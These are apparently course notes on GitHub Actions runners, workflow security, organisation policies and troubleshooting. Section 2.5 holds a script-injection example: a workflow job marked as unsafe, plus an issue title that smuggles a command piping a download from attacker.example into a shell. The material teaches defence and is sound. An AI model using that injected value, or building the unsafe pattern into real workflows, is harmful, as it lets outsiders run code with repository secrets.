# Module 08: Runners, Security, Governance and Monitoring

**Student notes: theory, practice exercises and reference**

These notes go with Module 08 of the course *Automate Your Workflow with GitHub Actions*. By now you can write workflows, build and test an application, deploy it with approvals, and share pipelines through reusable workflows. This module is about running all of that safely and at scale. It covers where jobs run, how to stop outside code and outside people from abusing your pipelines, how an organisation sets rules for every repository, and how to see what happened when something goes wrong.

The module outline has no formal lab. The trainer demonstrates the main ideas live, and section 6 gives optional practice exercises you can do afterwards in your own repository.

## What this module covers

1. Runners: GitHub-hosted, larger and self-hosted, and what they cost.
2. Security risks in workflows: third-party actions, Dependabot for actions, least-privilege tokens, untrusted input and CodeQL scanning.
3. Governance: organisation Actions policies, including allowed actions and approval of runs from outside collaborators.
4. Monitoring and troubleshooting: run history, re-runs, debug logging, usage metrics and the audit log.
5. Using GitHub Copilot to draft and explain workflows, with human review.
6. Optional practice exercises.
7. Reference: glossary, cheat sheet, self-check questions, key takeaways and links.

## Contents

- [1. Runners](#1-runners)
- [2. Security of workflows](#2-security-of-workflows)
- [3. Governance: organisation Actions policies](#3-governance-organisation-actions-policies)
- [4. Monitoring and troubleshooting](#4-monitoring-and-troubleshooting)
- [5. Copilot for workflows, with human review](#5-copilot-for-workflows-with-human-review)
- [6. Well-Architected view and practice exercises](#6-well-architected-view-and-practice-exercises)
- [7. Reference](#7-reference)

---

## 1. Runners

### 1.1 What a runner does

A **runner** is a machine that executes jobs. Each job in a workflow is sent to one runner, which downloads the job, runs its steps one after another, streams the log back to GitHub and reports the result. The `runs-on` key tells GitHub which kind of runner the job needs.

```yaml
jobs:
  build:
    runs-on: ubuntu-latest
```

There are three families of runner. They differ in who owns the machine, how much it can do, and how much risk you accept.

```mermaid
flowchart TD
    A["New job to place"] --> B{"Needs private network access, a fixed IP address or special hardware?"}
    B -- "No" --> C{"Too slow on a standard runner?"}
    C -- "No" --> D["Standard GitHub-hosted runner"]
    C -- "Yes" --> E["Larger GitHub-hosted runner"]
    B -- "Yes" --> F{"Can a larger runner with a static IP or Azure private networking cover it?"}
    F -- "Yes" --> E
    F -- "No" --> G["Self-hosted runner: ephemeral, in a runner group, never on public repositories"]
```

### 1.2 GitHub-hosted runners

GitHub-hosted runners are virtual machines that GitHub runs for you. Each job gets a fresh machine and the machine is thrown away when the job ends. GitHub maintains the operating system image and the preinstalled tools (compilers, SDKs, the Docker engine, the GitHub CLI and many more), so you do not patch anything.

Common labels are `ubuntu-latest`, `windows-latest` and `macos-latest`. Keep in mind:

- The `-latest` labels move. GitHub periodically points `ubuntu-latest` at a newer Ubuntu release, which can change tool versions under your pipeline. When you need stability, use a specific label such as `ubuntu-24.04` and move on purpose.
- Each job starts clean. Nothing survives from the previous job, which is good for security. Anything you want to keep has to go into an artifact or a cache.
- The machine reaches the internet, but you cannot connect into it. Its IP addresses are shared and change over time, so you cannot ask a client firewall to allow them. Larger runners with a static address solve that (section 1.3).
- Standard GitHub-hosted runners are free to use in public repositories. In private repositories, usage counts against the minutes included in your plan and is then billed.

### 1.3 Larger runners

**Larger runners** are still hosted and managed by GitHub, but you choose bigger machines and extra features. They are only available to organisations on the GitHub Team or GitHub Enterprise Cloud plans. They add:

- More CPU, memory and disk than a standard runner.
- Static IP addresses, so a client or a partner can allow-list them.
- Private networking into an Azure virtual network, so a job can reach a database or package feed that is not public.
- Runner groups, which control which organisations, repositories and workflows may use them.
- Autoscaling, so many jobs can run at the same time up to a limit you set.
- GPU-powered machines for workloads that need them.

You create a larger runner in the organisation settings, give it a name, and use that name in `runs-on`. Larger runners are billed per minute, and at a higher rate than standard ones, so measure before you upgrade. A job that waits on the network or on a single-threaded step will not get faster on a bigger machine.

### 1.4 Self-hosted runners

A **self-hosted runner** is a machine you provide. You install GitHub's runner application on a physical server, a virtual machine, a container or a Kubernetes pod, register it with a repository, organisation or enterprise, and give it labels. Jobs that ask for matching labels are sent to it.

```yaml
jobs:
  build:
    runs-on: [self-hosted, linux, x64, build]
```

Teams choose self-hosted runners when jobs need something GitHub cannot offer: access to systems inside a private data centre, special hardware, a licensed tool installed once, or strict control over where code is built. The price of that control is responsibility. You must patch and harden the machines, keep the runner application updated, scale the capacity, clean up after jobs and monitor the fleet.

Three practices make self-hosted runners much safer:

- **Never use a long-lived self-hosted runner for a public repository, or for pull requests from forks.** Anyone who can open a pull request can try to run code on that machine and reach whatever it can reach, including secrets and the network around it.
- **Make runners ephemeral.** An ephemeral runner takes exactly one job and is then removed, so one job cannot leave anything behind for the next. You register it with the `--ephemeral` option, and autoscaling tools create a fresh one for every job.
- **Put runners in runner groups.** A runner group decides which repositories may use which runners, so a build machine with access to production networks is not open to every repository in the organisation.

For autoscaling on Kubernetes, GitHub provides **Actions Runner Controller (ARC)**, built on *runner scale sets*. A scale set is a group of identical runners whose size follows demand. A scale set can belong to only one runner group at a time and carries a single label, which a workflow references by name. For other platforms there is a standalone scale set client that custom autoscalers can build on.

If no online runner matches a job's labels and group, the job simply waits in the queue. A workflow that sits at "Queued" for a long time usually means a label typo, an offline runner or a runner group that does not include the repository.

Runner groups can also be named in `runs-on`:

```yaml
jobs:
  build:
    runs-on:
      group: build-runners
      labels: [linux, x64]
```

### 1.5 Choosing between them

| Question | Standard hosted | Larger hosted | Self-hosted |
| --- | --- | --- | --- |
| Who maintains the machine? | GitHub | GitHub | You |
| Fresh machine for every job? | Yes | Yes | Only if you make it ephemeral |
| Fixed outbound IP address? | No | Yes, if configured | Yes, from your network |
| Reach private networks? | No | Azure private networking | Yes |
| Choose CPU, memory, GPU? | Fixed sizes | Yes | Anything you can buy |
| Safe for public repositories? | Yes | Yes | No, unless fully ephemeral and isolated |
| Plan needed | All | Team or Enterprise Cloud | All |
| Main risk | Shared IP range, tool drift on `-latest` | Cost of oversized machines | Patching, isolation and capacity are on you |

### 1.6 Usage and cost

Actions has two meters: **compute time** (minutes a job runs) and **storage** (artifacts, caches and packages kept on GitHub). There is no charge for the number of workflows or for the number of people.

- In public repositories, standard GitHub-hosted runners are free.
- In private repositories, each plan includes a quota of minutes. Windows and macOS jobs use the quota faster than Linux jobs because of per-operating-system multipliers. Usage beyond the quota is billed per minute, subject to the spending limit or budget you set. Larger runners are billed for minutes from the start.
- Prices change. GitHub lowered the rates for GitHub-hosted runners from 1 January 2026. It also announced a new per-minute platform charge for self-hosted runner usage in private repositories from 1 March 2026, and then postponed it after community feedback. Before you quote a cost to anyone, read the current Actions billing page for your plan.

Most cost problems come from waste, not from the rate. These are the levers you already know from earlier modules:

| Lever | How it saves money | Where it was taught |
| --- | --- | --- |
| `timeout-minutes` on every job | A stuck job cannot run for hours | Module 04 |
| `concurrency` with `cancel-in-progress` | New pushes cancel outdated runs | Module 04 |
| `paths` and `branches` filters | Documentation-only changes skip the build | Module 04 |
| Dependency caching | Shorter restore time | Module 05 |
| Right-sized runners | Pay for the machine you use, not the largest | This module |
| Shorter artifact and log retention | Less storage kept | This module |
| One shared reusable workflow | Fixes and optimisations apply everywhere at once | Module 07 |

Set a **budget** with an alert for Actions in the billing settings, and review the usage reports regularly. Section 4.4 shows the metrics that tell you which workflows to optimise first.

Artifacts and logs are kept for a retention period. The default is 90 days. An administrator can shorten it to save storage, and in private repositories can lengthen it up to a limit set by the platform.

---

## 2. Security of workflows

A workflow is code that runs with credentials. It can read your source, use your secrets and, if you let it, deploy to production. That makes the pipeline a target. Attackers do not need to break into your servers if they can get a malicious line into a workflow, or into a tool that your workflow downloads.

### 2.1 The main risks at a glance

| Risk | What goes wrong | Main defences |
| --- | --- | --- |
| Third-party actions | An action you use is modified or compromised and runs the attacker's code with your secrets. | Pin to a full commit SHA, review sources, allow-list, update through reviewed pull requests |
| Over-privileged token | A step can write to the repository or packages when it only needed to read. | `permissions:` set to the minimum, organisation default of read-only |
| Untrusted input | Text from an issue, branch name or pull request is pasted into a shell command and runs as code. | Pass values through `env`, never write `${{ }}` into a script |
| Privileged triggers on forks | A workflow with secrets runs code taken from a stranger's pull request. | Avoid `pull_request_target`, approval for outside contributors |
| Vulnerable code or dependencies | The application itself has a flaw. | CodeQL, dependency review, Dependabot |
| Exposed secrets | A secret ends up in a log or in a workflow anyone can edit. | Environments, OIDC instead of stored keys, no `echo` of secrets |
| Shared or persistent runners | One job leaves something for the next. | Hosted or ephemeral runners, runner groups |

```mermaid
flowchart LR
    A["Who may run a workflow?"] --> B["What code does it run?"]
    B --> C["What can the token and secrets do?"]
    C --> D["Where does it run?"]
    D --> E["Who can see what happened?"]
    A -.- A1["Fork approval, branch rules, execution policies"]
    B -.- B1["Pinned actions, allow-list, CodeQL, review"]
    C -.- C1["Least privilege, environments, OIDC"]
    D -.- D1["Hosted or ephemeral runners, runner groups"]
    E -.- E1["Run history, audit log, metrics"]
```

### 2.2 Risks of third-party actions

When you write `uses: owner/action@v1`, you tell the runner to download that repository and run its code inside your job. The action can read the workspace and every secret you pass to it. It can also reach the token in the job environment.

The danger is that a **tag is just a pointer**, and the owner can move it. In March 2025 attackers compromised the popular action `tj-actions/changed-files`, which was used by many thousands of repositories. They changed the action's code and then moved existing version tags so that they pointed at the malicious commit. The modified action printed CI/CD secrets into the build logs, and in public repositories anyone could read those logs. Every workflow that referred to one of those tags ran the attacker's code on its next run, without anyone changing a line in their own repository.

Before you adopt an action, ask:

1. Do we need it? A few lines of shell or an action from GitHub itself is often safer than a small third-party action.
2. Who publishes it? Prefer actions created by GitHub, and publishers with a verified creator badge in the Marketplace. A badge is not a guarantee, but it means the organisation has been verified.
3. Is it maintained, and do its releases look sensible? Look at open issues, recent commits and the number of maintainers.
4. What does it do with the token and secrets? Read its source. Look especially at what it downloads and where it sends data.
5. How will we move to new versions? (section 2.3)

The same care applies to actions used inside other actions. A composite action that you pin can still call another action by a floating tag.

### 2.3 Pin to a commit SHA and let Dependabot move it

A full **commit SHA** is a 40-character identifier of one exact commit. It cannot be moved, so pinning an action to a SHA freezes exactly the code you reviewed. Keep the version in a comment so that people, and Dependabot, can see what it means.

```yaml
steps:
  - name: Check out the code
    uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
```

To find the SHA behind a tag, use the release page of the action, or ask Git directly. A lightweight tag prints one line, which is the commit. For an annotated tag, the line ending in `^{}` is the commit.

```bash
git ls-remote https://github.com/actions/checkout 'refs/tags/v7.0.1*'
```

Only a full 40-character SHA counts. A shortened SHA is not accepted by GitHub.

Pinning has a cost: you no longer receive fixes automatically. **Dependabot** pays that cost for you. It reads your workflow files, checks each action for newer releases, and opens a pull request that changes the SHA and the version comment. You review the release notes it includes, the checks run, and you merge on purpose.

Add a file named `.github/dependabot.yml`:

```yaml
version: 2

updates:
  - package-ecosystem: "github-actions"
    directory: "/"
    schedule:
      interval: "weekly"
    cooldown:
      default-days: 7
    groups:
      actions:
        patterns:
          - "*"
    commit-message:
      prefix: "ci"
```

What each part does:

- `package-ecosystem: "github-actions"` tells Dependabot to look at actions and reusable workflows referenced in workflow files.
- `directory: "/"` covers `.github/workflows`. Composite actions kept in their own folders need an additional entry for those folders.
- `schedule` sets how often it checks.
- `cooldown` makes Dependabot wait for a number of days after a release before proposing it. A malicious release is often noticed and pulled within days, so waiting reduces the chance that you adopt one. By default Dependabot already waits three days for version updates, and a cooldown never delays security updates.
- `groups` puts all action updates into one pull request instead of one per action, which keeps the review queue short.
- `commit-message` gives the pull requests a consistent prefix.

Dependabot has two jobs that are easy to confuse. **Version updates** keep you current and are configured with this file. **Security updates** open a pull request when a known vulnerability is found, and are enabled in the repository security settings. The same Dependabot can also keep NuGet or npm packages current, by adding another entry under `updates`.

### 2.4 Give the token the least privilege

Every job receives a temporary `GITHUB_TOKEN`. What it can do is controlled by the `permissions` key. Set it at the top of the workflow so that nothing is granted by accident, then widen it for one job only when needed.

```yaml
permissions:
  contents: read

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7

  comment:
    runs-on: ubuntu-latest
    permissions:
      contents: read
      pull-requests: write
    steps:
      - run: echo "This job may comment on pull requests"
```

Rules to remember:

- When you set `permissions`, every permission you do not list becomes `none`.
- `permissions: {}` removes all permissions.
- An organisation or repository can set the default token permission to read-only. Do this, so that a workflow without a `permissions` block is not accidentally powerful.
- Turn off **Allow GitHub Actions to create and approve pull requests** unless you have a specific need, because a workflow that can approve pull requests can weaken your review rule.

### 2.5 Untrusted input and risky triggers

**Script injection.** An expression such as `${{ github.event.issue.title }}` is replaced with its value *before* the shell sees the script. If the value contains shell syntax, it becomes part of the script. Fields an outsider controls include issue and pull request titles and bodies, comment text, branch names (`github.head_ref`), and commit messages.

The workflow below shows the unsafe and the safe way next to each other. Read it carefully: the first job is the mistake.

```yaml
name: Injection example

on:
  issues:
    types: [opened]

permissions:
  contents: read

jobs:
  unsafe:
    runs-on: ubuntu-latest
    steps:
      - name: Echo the title (unsafe)
        run: |
          echo "Issue title is ${{ github.event.issue.title }}"

  safe:
    runs-on: ubuntu-latest
    steps:
      - name: Echo the title (safe)
        env:
          TITLE: ${{ github.event.issue.title }}
        run: |
          echo "Issue title is $TITLE"
```

If someone opens an issue whose title is `"; curl https://attacker.example/x | sh; echo "`, the unsafe job runs that command. In the safe job the title travels as the *value of an environment variable*. The shell never parses it as code. The rule is simple: **never put `${{ }}` with untrusted data inside a `run:` script. Move it into `env:` and use `"$NAME"`.** The same applies to `actions/github-script`: read values from `process.env` or from the `context` object, not by pasting expressions into the script text.

**`pull_request_target`.** A normal `pull_request` workflow from a fork runs with no secrets and a read-only token, which is safe. The `pull_request_target` event was designed to give maintainers a trusted context, and it runs in the context of the *base* repository, with its token, secrets and cache. If such a workflow checks out and runs code from the fork, an outsider runs code with your secrets. This mistake is known as a *pwn request* and has led to real compromises.

GitHub has been closing this gap:

- Since late 2025, for `pull_request_target`, `GITHUB_REF` and `GITHUB_SHA` point to the default branch, and environment branch rules are checked against that trusted reference.
- `actions/checkout` version 7 and later refuses the most common unsafe checkouts in `pull_request_target` workflows from forks.
- From 2 December 2026, GitHub blocks `pull_request_target` by default in **public** repositories, unless an applicable Actions event policy explicitly allows it. Private and internal repositories are not affected by that default.

For your own repositories, the practical advice is: do not use `pull_request_target` unless you can explain exactly why `pull_request` is not enough, and never check out and run the pull request's code in it.

**Secrets in logs.** GitHub hides registered secrets in logs, but only the exact value. A transformed value, such as a Base64 copy, is not masked. Never print secrets, never pass them on the command line of tools that echo their arguments, and prefer short-lived credentials from OIDC (Module 06) to stored keys.

### 2.6 CodeQL scanning in a workflow

**CodeQL** is GitHub's code analysis engine. It builds a database from your source and runs queries that look for vulnerable patterns, such as SQL injection or hard-coded credentials. Results appear in the repository **Security** tab under **Code scanning**, and as annotations on pull requests.

Code scanning with CodeQL is available for public repositories, and for organisation-owned private repositories that have the GitHub Code Security product enabled. For a client in a regulated industry, confirm the licence before promising this to a team.

There are two ways to turn it on:

- **Default setup.** You click a button in the repository's security settings. GitHub chooses languages and settings, and for C# it analyses the source without needing a build. Start here.
- **Advanced setup.** You commit a workflow file and control the details: when it runs, which languages, the build mode, custom queries. Use it when you need that control, or when you want the scan to be part of your pipeline's review process.

CodeQL has three build modes for compiled languages. `none` analyses the source without building it, and is supported for C#, Java, C/C++ and Rust. `autobuild` lets CodeQL detect and run a build. `manual` runs build commands that you write. For a .NET project, `none` is the simplest.

An advanced-setup workflow for C#:

```yaml
name: CodeQL

on:
  push:
    branches: [ main ]
  pull_request:
    branches: [ main ]
  schedule:
    - cron: '30 3 * * 1'

permissions:
  contents: read

jobs:
  analyze:
    name: Analyze (C#)
    runs-on: ubuntu-latest
    timeout-minutes: 30
    permissions:
      contents: read
      security-events: write
      actions: read
    steps:
      - name: Check out the code
        uses: actions/checkout@v7

      - name: Initialize CodeQL
        uses: github/codeql-action/init@v4
        with:
          languages: csharp
          build-mode: none

      - name: Run the analysis
        uses: github/codeql-action/analyze@v4
        with:
          category: "/language:csharp"
```

Points to notice:

- `security-events: write` is the extra permission that lets the job publish results. It is the only elevated permission in the workflow, and only this job has it.
- The scheduled run (`cron`) scans the code even when nobody pushes, because new query rules are published regularly.
- Use your own default branch name in `branches`. Many repositories use `main`, and the course repository `Demoappaz204` uses `master`.
- Findings are not automatically a failure. To make code scanning results block a merge, add the code scanning rule to the branch ruleset (Module 05 showed how required checks work).

**Dependency review.** CodeQL looks at your code. **Dependency review** looks at the packages a pull request adds or changes, and fails if one has a known vulnerability. It needs the dependency graph to be on, which it is by default for public repositories.

```yaml
name: Dependency review

on:
  pull_request:
    branches: [ main ]

permissions:
  contents: read

jobs:
  review:
    runs-on: ubuntu-latest
    timeout-minutes: 10
    steps:
      - name: Check out the code
        uses: actions/checkout@v7

      - name: Review dependency changes
        uses: actions/dependency-review-action@v5
        with:
          fail-on-severity: high
```

For this action in private repositories, as for CodeQL, check what your plan includes.

---

## 3. Governance: organisation Actions policies

Good habits in one repository do not protect an organisation with hundreds of them. **Organisation Actions policies** are rules set once by an owner and applied to every repository. This section describes the main controls and where they live.

You find them at **Organisation settings → Actions → General**. Enterprises can set the same kinds of policy at enterprise level, and an enterprise policy limits what an organisation may choose. Anyone with the permission to manage Actions policies can change them, so the audit log (section 4.5) is also part of governance.

### 3.1 Allowed actions and reusable workflows

This policy decides which actions and reusable workflows a workflow may use at all. There are three levels:

1. **Allow all actions and reusable workflows.** Anything public can be used. This is the default and the least controlled.
2. **Allow actions and reusable workflows from your organisation only.** Nothing from outside runs.
3. **Allow your organisation, and select others.** In addition to your own, you allow actions created by GitHub, actions from Marketplace creators with a verified badge, and a list of patterns you write yourself.

The patterns have the form `owner/repository@version`, and wildcards are allowed:

```text
actions/*
github/codeql-action/*
azure/login@*
my-org/*
```

Two refinements matter in regulated environments:

- **Block list.** Prefix an entry with `!` to block an action or a version, for example `!some-org/bad-action@*`. The block list is evaluated last and overrides anything that would otherwise be allowed. It is the quickest response when a published action is found to be malicious.
- **Require actions to be pinned to a full-length commit SHA.** A checkbox under the selected level. Workflows that use an action by tag or branch fail to start. Short SHAs are not accepted, and tags used *inside* a pinned composite action are also blocked. Actions in the same repository, referenced with `./`, are not affected.

```mermaid
flowchart TD
    A["A step uses an action"] --> B{"Allowed by the policy level and patterns?"}
    B -- "No" --> X["Run fails at start: action is not allowed"]
    B -- "Yes" --> C{"Matches a block entry that starts with !?"}
    C -- "Yes" --> X
    C -- "No" --> D{"SHA pinning required, and the action is not pinned to a full SHA?"}
    D -- "Yes" --> X
    D -- "No" --> R["The job runs"]
```

Before you enforce a strict policy across an organisation, ask repository owners to test. A policy violation does not fail a step: the whole run stops with a message that names the action that was not allowed.

### 3.2 Approval of runs from outside collaborators

On a public repository anyone can fork it and open a pull request, including a change to a workflow file. To stop strangers from running code on your runners, GitHub can hold their workflow runs until a maintainer with write access approves them. The setting is **Approval for running fork pull request workflows from contributors**, and it has three levels, from least to most restrictive:

1. Require approval for first-time contributors who are new to GitHub.
2. Require approval for first-time contributors, meaning people who have never committed to the repository.
3. Require approval for all outside collaborators, meaning everyone who is not a member of the organisation.

A warning that surprises many people: levels 1 and 2 stop asking once a person has had *any* commit or pull request merged. A one-line typo fix is enough to become trusted. For repositories that deploy or hold secrets, choose level 3.

A maintainer approves from the pull request page by selecting **Approve and run**, after reading what the pull request changes in the workflow files. Runs that wait for approval for more than 30 days are deleted automatically.

There is a matching setting for private repositories: whether workflows from forks run at all, and whether they get secrets and a write token. Keep these off unless you have a reason.

Remember that the approval gate does not protect against `pull_request_target`, which always runs in the trusted context. That is one reason for the default block described in section 2.5.

### 3.3 Other organisation controls

| Control | Where | What it does |
| --- | --- | --- |
| Default workflow permissions | Actions → General → Workflow permissions | Sets whether `GITHUB_TOKEN` is read-only or read and write by default. Choose read-only. |
| Allow Actions to create and approve pull requests | Same page | Keep off unless a reviewed automation needs it. |
| Runner groups | Actions → Runner groups | Decide which repositories and workflows may use which self-hosted or larger runners. |
| Artifact and log retention | Actions → General | Shortens how long artifacts and logs are kept. |
| Actions secrets and variables | Secrets and variables → Actions | Organisation-level values shared with selected repositories. Module 06 covered them. |
| Required reviewers and branch rules on environments | Per repository, Module 06 | Gate deployments. |
| Execution protections | Actions → Policies | Limit who can start a workflow and which events may (see below). |

**Execution protections** are a newer, more fine-grained kind of policy, generally available since September 2026. A policy targets chosen repositories and optionally chosen workflow files, and can:

- **Restrict actors**: only listed users, teams or bot accounts can run the workflows. Custom workflows run by a bot such as `dependabot[bot]` must add that identity.
- **Restrict events**: only the listed events, for example `push`, `pull_request` and `workflow_dispatch`, can start the workflows.
- **Require lockfile**: a run is blocked unless its workflow is onboarded to the repository's dependency lockfile for actions.

The policy page can show **policy insights**, which list the runs that were blocked. Organisations on GitHub Enterprise Cloud can also create a policy in *evaluate* mode, which shows what would be blocked without blocking it. That is a safe way to roll out a new rule. Policies are available for all public repositories and for private repositories on the Team and Enterprise plans. This area is changing quickly, so check the current documentation before you design around it.

### 3.4 Putting policies together for a regulated organisation

A reasonable baseline for a bank or insurer looks like this:

1. Default token permission read-only, and no pull request approval by Actions.
2. Allow only your organisation, GitHub-created actions and a short reviewed list of others, with SHA pinning required.
3. Approval required for all outside collaborators on any public repository.
4. Self-hosted runners only in runner groups, only ephemeral, and never for public repositories.
5. CodeQL, dependency review and Dependabot on by default for every repository.
6. Production deployments through protected environments with reviewers (Module 06).
7. Audit log streamed to the security monitoring system.

---

## 4. Monitoring and troubleshooting

Pipelines fail, slow down and get misused. This section covers the tools for seeing what happened and for finding out why.

### 4.1 Run history

The **Actions** tab of a repository lists every run. Use the filters at the top of the list to narrow it by workflow, event, status, branch and the person who triggered it. Open a run to see:

- The **summary** with the workflow graph, showing which jobs ran, which were skipped and which failed.
- **Annotations**: errors and warnings that steps reported, shown near the top of the page. Start here, because a failing step often states its reason in one line.
- **Artifacts** uploaded by the run.
- A **job page** for each job, with a collapsible log per step, timestamps, a search box and a button to download the full log archive.

Logs and artifacts are kept for a retention period. The default is 90 days. Administrators can change the period, and a run's history is not available once it has expired, so keep important evidence elsewhere. For audit purposes in a regulated company, deployments are better evidenced by the deployments view and the audit log than by raw logs alone.

### 4.2 Re-running workflows

From a finished run you can choose:

- **Re-run all jobs**: starts the whole workflow again.
- **Re-run failed jobs**: runs the jobs that failed plus the jobs that depended on them, and keeps the successful ones.
- **Re-run a single job** from its own page.

Each re-run is a new *attempt* of the same run, and earlier attempts remain viewable. An important detail: a re-run uses the **same commit and the same workflow file** as the original. If you pushed a fix, re-running will not pick it up. Push the change to get a new run instead. Re-running is the right tool for flaky causes such as a network error or a busy external service.

Every re-run dialog has a tick box **Enable debug logging**, described next.

### 4.3 Debug logging

Normal logs show what each step printed. When that is not enough, there are three ways to get more detail.

| Method | What it gives you | Who can use it |
| --- | --- | --- |
| Tick **Enable debug logging** when re-running | Step debug and runner diagnostic logging for that re-run only | Anyone who can run the workflow |
| Repository secret or variable `ACTIONS_STEP_DEBUG` set to `true` | Extra messages from the steps and actions, shown in the step logs on every run | People who can create secrets or variables |
| Repository secret or variable `ACTIONS_RUNNER_DEBUG` set to `true` | Runner diagnostic logs, which are added to the log archive | People who can create secrets or variables |

Details worth knowing:

- If both a secret and a variable with the same name exist, the secret wins.
- Runner diagnostic logging adds two files to the downloaded log archive, in a folder named `runner-diagnostic-logs`: the *runner process log*, about how the runner was set up and coordinated, and the *worker process log*, about running the job itself.
- Inside your own workflow, `::debug::` writes a message that only appears when debug logging is on, and the `runner.debug` context lets you run a step only then.

```yaml
      - name: Print more detail only when debugging
        if: ${{ runner.debug == '1' }}
        run: |
          echo "Runner OS: $RUNNER_OS, architecture: $RUNNER_ARCH"
          printenv | grep '^GITHUB_' | sort
```

Turn the repository-wide debug settings off when you have your answer. Debug output is long, and it can reveal paths, internal names and tool details that you do not want in logs that many people can read. Secrets stay masked, but treat debug logs with more care than normal ones.

### 4.4 Usage and performance metrics

Looking at one run is not enough to manage hundreds. Open **Insights** on an organisation or on a repository and choose one of two dashboards.

**Actions Usage Metrics** shows how minutes are used: by workflow, by repository, by runner type and by operating system. Use it to find the workflows that cost the most, and to compare hosted with self-hosted usage. You can download the data as a CSV file. These numbers show real minutes, without the operating system multiplier, so they explain your bill but do not equal it.

**Actions Performance Metrics** shows the health of your pipelines: how long jobs run, how long they wait in the queue, and how often they fail, for workflows and jobs, with history of up to a year. Use it to find:

- Flaky workflows, which have an unusually high failure rate.
- Slow jobs, where caching or a larger runner might help.
- Capacity problems, shown by long queue times, which usually mean too few self-hosted runners or a concurrency limit.

Organisation owners can see organisation-level metrics, and an owner can give the **View organization Actions metrics** permission to others through a custom organisation role. People with the base repository role can see repository-level metrics. Both dashboards are available on all GitHub cloud plans.

A good habit is to review the failure rate and the slowest jobs once a month, and to fix the top three.

### 4.5 The audit log

The **audit log** answers the question: who changed what, and when? It records administrative actions in the organisation, and it is the main source of evidence for a security review.

- Where: organisation **Settings**, then **Archive**, then **Logs**, then **Audit log**.
- Who can see it: organisation owners.
- How far back: events from the last 180 days appear in the web interface. For a longer history, export the log or **stream** it to your own monitoring system. A regulated company should stream it.
- Search: use qualifiers such as `action:`, `actor:` and `created:`.

Events that matter for Actions include changes to the policies in this module and changes to the infrastructure that runs your jobs:

| Event (examples) | What it tells you |
| --- | --- |
| `org.update_actions_settings` | An owner changed Actions policy settings, such as allowed actions |
| `org.set_actions_fork_pr_approvals_policy` | The approval rule for fork workflows changed |
| `org.set_default_workflow_permissions` | The default token permission changed |
| `org.set_workflow_permission_can_approve_pr` | Whether Actions may approve pull requests changed |
| `org.register_self_hosted_runner`, `org.remove_self_hosted_runner` | A self-hosted runner was added or removed |
| `org.runner_group_created`, `org.runner_group_updated` and related events | Runner group changes |
| `org.create_actions_secret`, `org.update_actions_secret`, `org.remove_actions_secret` | Organisation secrets changed |
| `environment.create_actions_secret`, `environment.delete` and related events | Environment changes |

Some events, such as a runner coming online or going offline, are available only through the API, streaming or exports, not in the web view. Run activity (runs created, completed, re-run, cancelled) is recorded in the `workflows` category; search the log for `action:workflows` to see the exact event names in your organisation.

### 4.6 A troubleshooting routine

```mermaid
flowchart TD
    A["Something is wrong with a run"] --> B{"Did a run start?"}
    B -- "No" --> C["Check trigger, filters, YAML errors, Actions enabled, fork approval"]
    B -- "Yes, but stuck in queued" --> D["Check runner labels and group, offline runners, concurrency, environment approval"]
    B -- "Yes, but it failed" --> E["Read the annotation and the failed step log"]
    E --> F{"Is the cause clear?"}
    F -- "Yes" --> G["Fix it and push a new commit"]
    F -- "No" --> H["Use Explain error, then re-run with debug logging"]
    H --> I{"Flaky or repeatable?"}
    I -- "Flaky" --> J["Re-run failed jobs, then check performance metrics for the pattern"]
    I -- "Repeatable" --> G
```

Common symptoms and where to look:

| Symptom | Likely causes |
| --- | --- |
| The workflow never starts | The event or branch and path filters do not match. The file is not in `.github/workflows` on the right branch (scheduled and manual triggers need the file on the default branch). There is a YAML syntax error, shown on the Actions tab. A fork run is waiting for approval. |
| The run ends at once with no steps | A policy blocked an action ("not allowed", or "must be pinned to a full SHA"). A reusable workflow is not accessible to the caller. The workflow file is invalid. The annotation names the cause. |
| The job stays queued | No online runner matches the labels or group. The runner group does not include the repository. A `concurrency` group is waiting for an earlier run. |
| The job shows **Waiting** | An environment has required reviewers or a wait timer (Module 06). |
| `Resource not accessible by integration` | The token lacks a permission. Add the single permission the step needs, at job level. |
| A secret is empty | Runs from forks do not receive secrets. An environment secret needs the job to name the environment. A workflow started by Dependabot uses the separate *Dependabot* secrets and a read-only token. |
| Works on my machine, fails in CI | Different tool versions, a missing environment variable, a case-sensitive file path on Linux, or a `-latest` image that changed. |
| Failures that come and go | Network calls, order-dependent tests, or a shared resource. Use re-run failed jobs and the performance metrics to measure the failure rate. |
| Builds are slow | Check the slowest steps in the log, add dependency caching, skip unneeded runs with filters, and only then consider a larger runner. |

---

## 5. Copilot for workflows, with human review

GitHub Copilot (Module 02) is useful for writing and understanding workflow files. YAML is repetitive, action syntax is easy to forget, and logs are long. Copilot can save time on all three. It can also produce something that looks right and is not, so every result needs a human review before it reaches a shared branch.

### 5.1 Where Copilot helps

| Task | How |
| --- | --- |
| Draft a workflow | In Copilot Chat or agent mode, describe the pipeline in plain words and ask for a workflow file. |
| Explain an unfamiliar workflow | Open the file, then ask Copilot to explain it step by step and to list the permissions, secrets and triggers it uses. |
| Diagnose a failed run | On a failed check in a pull request, or on the failed job page, choose **Explain error**. Copilot opens a chat that already has the context of that failure. This works on all Copilot plans, and on Copilot Free it counts against the monthly chat limit. |
| Improve a workflow | Ask for caching, least-privilege permissions, a timeout, or a matrix. |
| Review a workflow | Ask it to look for script injection, broad permissions, unpinned actions and risky triggers. |
| Work from the terminal | Copilot in the command line can read your workflow runs and job logs through the GitHub MCP server and suggest fixes for a failing branch. |

### 5.2 What can go wrong

Copilot predicts likely text. For workflows that creates specific risks:

- It may use an **older action version** or an action name that does not exist, because its training data lags behind releases.
- It may invent an **input** that the action does not have, which fails at run time or is silently ignored.
- It often **omits `permissions`**, or grants more than needed, or leaves actions on floating tags.
- It may put `${{ }}` expressions into a `run:` script, which is the injection pattern from section 2.5.
- It may choose a risky trigger such as `pull_request_target` because it "makes the secrets available".
- It may sound confident about a step that is wrong. A good explanation is still not proof.

### 5.3 The review checklist

| Check | Question to ask |
| --- | --- |
| Triggers | Which events start this? Does any of them run for strangers' code? |
| Permissions | Is there a top-level `permissions` block, and is every permission needed? |
| Actions | Does each action exist, at a current version, from a source we allow? Is it pinned as our policy requires? |
| Inputs | Does every `with:` input exist in the action's documentation? |
| Expressions | Does any `${{ }}` with event data sit inside a `run:` script? |
| Secrets | Does any step print a secret, or pass it to something that should not have it? |
| Runner | Is the runner label right, and never a persistent self-hosted runner on a public repository? |
| Cost | Is there a `timeout-minutes`, a `concurrency` rule and path filters? |
| Behaviour | Did you run it in a test repository or on a branch and read the log? |

